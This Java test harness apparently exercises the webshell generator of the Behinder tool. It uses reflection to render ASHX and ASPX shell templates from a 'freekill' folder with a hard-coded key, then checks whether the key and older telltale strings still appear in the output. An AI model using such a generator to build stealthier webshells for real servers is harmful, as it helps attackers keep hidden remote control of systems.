import java.lang.reflect.Method;
import java.nio.file.*;
import net.rebeyond.behinder.ui.controller.FreeShellPaneController;

public class GeneratorTest {
    public static void main(String[] a) throws Exception {
        FreeShellPaneController c = new FreeShellPaneController();
        Method rk = FreeShellPaneController.class.getDeclaredMethod("renderKey", int.class, String.class);
        rk.setAccessible(true);
        for (int m = 0; m <= 3; m++) {
            System.out.println("mode" + m + ": " + rk.invoke(c, m, "a06b3f422941428d"));
        }
        Method cf = FreeShellPaneController.class.getDeclaredMethod("csharpFinish",
                String.class, int.class, boolean.class, boolean.class, String.class);
        cf.setAccessible(true);
        String key = "a06b3f422941428d";
        for (String[] f : new String[][]{{"freekill/ashx_c6e_cls.ashx", "ASHX"}, {"freekill/aspx_c6e_cls.aspx", "ASPX"}}) {
            String tpl = new String(Files.readAllBytes(Paths.get(f[0])), "UTF-8");
            for (int mode = 0; mode <= 3; mode++) {
                String out = (String) cf.invoke(c, tpl, mode, true, true, key);
                boolean hasKey = out.contains(key);
                boolean hasOld = out.contains("e45e329feb5d925b");
                boolean hasNH = out.contains("NodeHandler");
                System.out.println(f[1] + " mode" + mode + " len=" + out.length()
                        + " keyPlain=" + hasKey + " oldKey=" + hasOld + " NodeHandler=" + hasNH);
                if (mode == 2) {
                    System.out.println("---- head ----");
                    for (String line : out.split("\n")) {
                        if (line.contains("static string") || line.contains("class ") || line.contains("static int")) System.out.println("   " + line);
                    }
                }
            }
        }
    }
}
